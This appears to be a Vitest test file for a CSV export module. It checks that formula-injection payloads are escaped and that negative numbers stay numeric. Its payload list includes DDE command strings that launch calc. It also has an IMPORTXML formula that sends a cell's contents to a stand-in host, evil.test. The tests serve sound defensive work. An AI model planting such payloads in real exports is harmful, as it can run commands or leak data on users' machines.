import { describe, expect, it } from "vitest";

import { buildCsv, csvFilename, formulaSafeCell } from "./csvExport";

// Kept in step with tests/test_result_export.py so both CSV producers apply the
// same rule.
const FORMULA_PAYLOADS = [
  "=1+1",
  "=cmd|' /C calc'!A0",
  '=IMPORTXML(CONCAT("http://evil.test/?v=", A1), "//a")',
  "@SUM(1+1)",
  "+cmd|' /C calc'!A0",
  "-2+3+cmd|' /C calc'!A0",
  "--comment",
  '=HYPERLINK("http://evil.test","click")',
  "\t=1+1",
  "\r=1+1",
  "   =1+1",
  "\tplain text after a tab",
  "@",
  "-",
];

const UNTOUCHED_VALUES = [
  "-42",
  "-3.14",
  "-1e5",
  "-1E-5",
  "-.5",
  "+42",
  "+1.5e3",
  "0",
  "42",
  "3.14",
  "Ada Lovelace",
  "a-b",
  "2026-08-03",
  "",
  "hello =world",
];

describe("buildCsv", () => {
  it("writes a header row followed by one line per row", () => {
    const csv = buildCsv(
      ["name", "score"],
      [
        { name: "Ada", score: 1 },
        { name: "Grace", score: 2 },
      ],
    );

    expect(csv).toBe("name,score\r\nAda,1\r\nGrace,2");
  });

  it("quotes fields containing commas, quotes, or newlines", () => {
    const csv = buildCsv(["a"], [{ a: 'x, "y"\nz' }]);

    expect(csv).toBe('a\r\n"x, ""y""\nz"');
  });

  it("renders null, undefined, and missing keys as empty fields", () => {
    const csv = buildCsv(["a", "b", "c"], [{ a: null, b: undefined }]);

    expect(csv).toBe("a,b,c\r\n,,");
  });

  it("serializes object cells as JSON", () => {
    const csv = buildCsv(["meta"], [{ meta: { id: 1 } }]);

    expect(csv).toBe('meta\r\n"{""id"":1}"');
  });

  it("escapes formula cells while keeping negative numbers numeric", () => {
    const csv = buildCsv(
      ["name", "amount"],
      [
        { name: "=cmd|' /C calc'!A0", amount: -42 },
        { name: "Ada", amount: -3.5 },
      ],
    );

    expect(csv.split("\r\n")).toEqual([
      "name,amount",
      "'=cmd|' /C calc'!A0,-42",
      "Ada,-3.5",
    ]);
  });

  it("escapes a formula column name", () => {
    expect(buildCsv(["=1+1"], []).split("\r\n")[0]).toBe("'=1+1");
  });

  it("still quotes a guarded cell that contains a comma or quote", () => {
    const csv = buildCsv(["formula"], [{ formula: '=CONCAT("a,b")' }]);

    expect(csv.split("\r\n")[1]).toBe('"\'=CONCAT(""a,b"")"');
  });
});

describe("formulaSafeCell", () => {
  it.each(FORMULA_PAYLOADS)("escapes the formula payload %j", (value) => {
    expect(formulaSafeCell(value)).toBe(`'${value}`);
  });

  it.each(UNTOUCHED_VALUES)("leaves %j untouched", (value) => {
    expect(formulaSafeCell(value)).toBe(value);
  });
});

describe("csvFilename", () => {
  it("keeps a filesystem-safe stem and appends .csv", () => {
    expect(csvFilename("Top customers / 2026")).toBe("Top-customers-2026.csv");
  });

  it("falls back to report for empty or unsafe names", () => {
    expect(csvFilename("***")).toBe("report.csv");
    expect(csvFilename("")).toBe("report.csv");
  });
});
